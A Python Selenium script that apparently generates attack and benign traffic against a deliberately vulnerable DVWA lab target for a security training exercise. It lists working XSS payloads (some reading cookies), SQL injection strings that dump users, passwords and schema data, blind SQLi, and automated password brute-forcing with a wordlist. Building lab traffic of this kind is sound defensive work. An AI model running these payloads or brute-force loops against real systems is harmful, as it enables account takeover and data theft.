#!/usr/bin/env python3
"""Selenium driver for the DVWA lab (cyberlab mission 285.dvwa_web_attacks).

A headless Chromium, driven by Selenium like the in-house Selenium framework of the attack description,
uses the real DVWA web forms. Modes:
  attack-brute       logout, 10 wrong passwords on login.php then the right one; 30 wrong passwords
                     on vulnerabilities/brute (GET form) then the right one; ~0.3 s think time
  attack-brute-slow  24 guesses on vulnerabilities/brute, one every ~7.5 s (a slow, steady guesser)
  attack-xss         reflected XSS (xss_r, GET), stored XSS (xss_s, POST guestbook), DOM XSS (xss_d)
  attack-sqli        SQL injection on sqli (GET id) and sqli_blind, a short burst
  benign             a normal user: one typo then the right password, browsing every module with
                     ordinary values (names with apostrophes, a guestbook message), one wrong and one
                     right password on the brute-force page
Every mode first resets the DVWA database through setup.php and sets the security level to low.
Lab credentials admin/password are DVWA's documented throwaway defaults.
"""
import socket, sys, time
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.support.ui import Select

BASE = "http://victim"
MODE = sys.argv[1] if len(sys.argv) > 1 else "attack-brute"

WORDLIST = ["123456", "12345678", "qwerty", "letmein", "monkey", "dragon", "111111", "baseball",
            "iloveyou", "trustno1", "sunshine", "master", "welcome", "shadow", "ashley", "football",
            "jesus", "michael", "ninja", "mustang", "password1", "abc123", "superman", "batman",
            "access", "hello", "charlie", "donald", "princess", "starwars", "whatever", "freedom"]

XSS_R = ["<script>alert('XSS')</script>",
         "<ScRiPt>alert(document.cookie)</ScRiPt>",
         "<img src=x onerror=alert(1)>",
         "<svg/onload=alert('xss')>",
         "<body onload=alert(1)>",
         "\"><script>alert(String.fromCharCode(88,83,83))</script>",
         "<iframe src=javascript:alert(1)>",
         "<a href=\"javascript:alert(1)\">click</a>"]
XSS_S = [("attacker", "<script>alert('stored')</script>"),
         ("eve", "<img src=x onerror=alert(document.cookie)>"),
         ("<b onmouseover=alert(1)>x</b>", "hello"),
         ("mallory", "<svg onload=alert(1)>")]
XSS_D = ["<script>alert(1)</script>", "English<img src=x onerror=alert(document.domain)>"]
SQLI = ["1' or '1'='1", "' or 1=1#", "1' union select user, password from users#",
        "1' and 1=0 union select null, version()#", "%' or '0'='0",
        "' union select table_name, null from information_schema.tables#",
        "1' order by 3#", "1' union select database(), user()#"]
SQLI_BLIND = ["1' and sleep(1)#", "1' and 1=1#", "1' and substring(version(),1,1)='5'#"]


def wait_victim(timeout=180):
    t0 = time.time()
    while time.time() - t0 < timeout:
        try:
            socket.create_connection(("victim", 80), 2).close()
            time.sleep(8)  # MySQL inside the DVWA container starts after Apache
            return
        except OSError:
            time.sleep(1)
    sys.exit("Error: DVWA did not open port 80")


def driver():
    o = Options()
    for a in ("--headless=new", "--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu",
              "--disable-background-networking", "--disable-component-update", "--disable-sync",
              "--no-first-run", "--disable-default-apps", "--disable-extensions",
              "--password-store=basic"):
        o.add_argument(a)
    o.set_capability("unhandledPromptBehavior", "dismiss")  # a successful XSS opens alert() boxes
    o.binary_location = "/usr/bin/chromium"
    d = webdriver.Chrome(service=Service("/usr/bin/chromedriver"), options=o)
    d.set_page_load_timeout(30)
    # the attacker's own browser ignores alert() boxes opened by stored payloads (no effect on the requests)
    d.execute_cdp_cmd("Page.addScriptToEvaluateOnNewDocument", {"source":
        "window.alert=function(){};window.confirm=function(){return true;};window.prompt=function(){return '';};"})
    return d


def fill(d, name, value):
    e = d.find_element(By.NAME, name)
    d.execute_script("arguments[0].removeAttribute('maxlength')", e)
    e.clear()
    e.send_keys(value)


def login(d, user, pw):
    d.get(BASE + "/login.php")
    fill(d, "username", user)
    fill(d, "password", pw)
    d.find_element(By.NAME, "Login").click()


def set_low(d):
    # (re)login when the session was lost, then set the security level to low
    for attempt in range(5):
        d.get(BASE + "/security.php")
        if d.find_elements(By.NAME, "security"):
            break
        time.sleep(2)
        login(d, "admin", "password")
    Select(d.find_element(By.NAME, "security")).select_by_value("low")
    d.find_element(By.NAME, "seclev_submit").click()


def setup(d):
    # MariaDB may still be starting: retry the reset and the login until the security page shows
    for attempt in range(8):
        d.get(BASE + "/setup.php")
        d.find_element(By.NAME, "create_db").click()
        time.sleep(3)
        login(d, "admin", "password")
        d.get(BASE + "/security.php")
        if d.find_elements(By.NAME, "security"):
            break
        time.sleep(5)
    Select(d.find_element(By.NAME, "security")).select_by_value("low")
    d.find_element(By.NAME, "seclev_submit").click()


def goto_form(d, path, field):
    # open a module page; if the form is missing (session lost, a payload broke the page), log in again
    for attempt in range(3):
        try:
            d.get(BASE + path)
            if d.find_elements(By.NAME, field):
                return True
        except Exception as e:
            print("retry", path, type(e).__name__)
        set_low(d)
    return False


def submit(d, path, fields, button):
    try:
        if not goto_form(d, path, list(fields)[0]):
            print("skip", path)
            return
        for k, v in fields.items():
            fill(d, k, v)
        if button.startswith("css:"):
            d.find_element(By.CSS_SELECTOR, button[4:]).click()
        else:
            d.find_element(By.NAME, button).click()
        print("sent", path, list(fields.values())[-1][:40])
    except Exception as e:
        print("error", path, type(e).__name__)


def brute_page(d, words, think):
    d.get(BASE + "/vulnerabilities/brute/")
    for w in words:
        fill(d, "username", "admin")
        fill(d, "password", w)
        d.find_element(By.NAME, "Login").click()
        time.sleep(think)


def main():
    wait_victim()
    d = driver()
    try:
        setup(d)
        if MODE == "attack-brute":
            d.get(BASE + "/logout.php")
            for w in WORDLIST[:10]:
                login(d, "admin", w)
                time.sleep(0.3)
            login(d, "admin", "password")
            set_low(d)
            brute_page(d, WORDLIST[:30] + ["password"], 0.3)
        elif MODE == "attack-brute-slow":
            brute_page(d, WORDLIST[:23] + ["password"], 7.5)
        elif MODE == "attack-xss":
            for p in XSS_R:
                submit(d, "/vulnerabilities/xss_r/", {"name": p}, "css:input[type=submit]")
                time.sleep(0.5)
            for n, m in XSS_S:
                submit(d, "/vulnerabilities/xss_s/", {"txtName": n, "mtxMessage": m}, "btnSign")
                time.sleep(0.5)
            for p in XSS_D:
                d.get(BASE + "/vulnerabilities/xss_d/?default=" + p)
                time.sleep(0.5)
        elif MODE == "attack-sqli":
            for p in SQLI:
                submit(d, "/vulnerabilities/sqli/", {"id": p}, "Submit")
                time.sleep(0.5)
            for p in SQLI_BLIND:
                submit(d, "/vulnerabilities/sqli_blind/", {"id": p}, "Submit")
                time.sleep(0.5)
        elif MODE == "benign":
            d.get(BASE + "/logout.php")
            login(d, "admin", "pasword")          # typo
            time.sleep(2)
            login(d, "admin", "password")
            set_low(d)
            for page in ("instructions.php", "about.php", "vulnerabilities/brute/"):
                d.get(BASE + "/" + page)
                time.sleep(1)
            brute_page(d, ["admin123", "password"], 3)
            for i in ("1", "2", "3"):
                submit(d, "/vulnerabilities/sqli/", {"id": i}, "Submit")
                time.sleep(1)
            submit(d, "/vulnerabilities/sqli_blind/", {"id": "1"}, "Submit")
            for n in ("Alice", "O'Neil & Sons", "Select Union Members"):
                submit(d, "/vulnerabilities/xss_r/", {"name": n}, "css:input[type=submit]")
                time.sleep(1)
            for n, m in (("Bob", "Great site, thanks!"), ("Carol", "Let's meet at 5 <3 - it's 1=1 fun")):
                submit(d, "/vulnerabilities/xss_s/", {"txtName": n, "mtxMessage": m}, "btnSign")
                time.sleep(1)
            d.get(BASE + "/vulnerabilities/xss_d/?default=French")
            time.sleep(1)
        else:
            sys.exit("Error: unknown mode " + MODE)
        time.sleep(2)
    finally:
        d.quit()
    print("done", MODE)


if __name__ == "__main__":
    main()
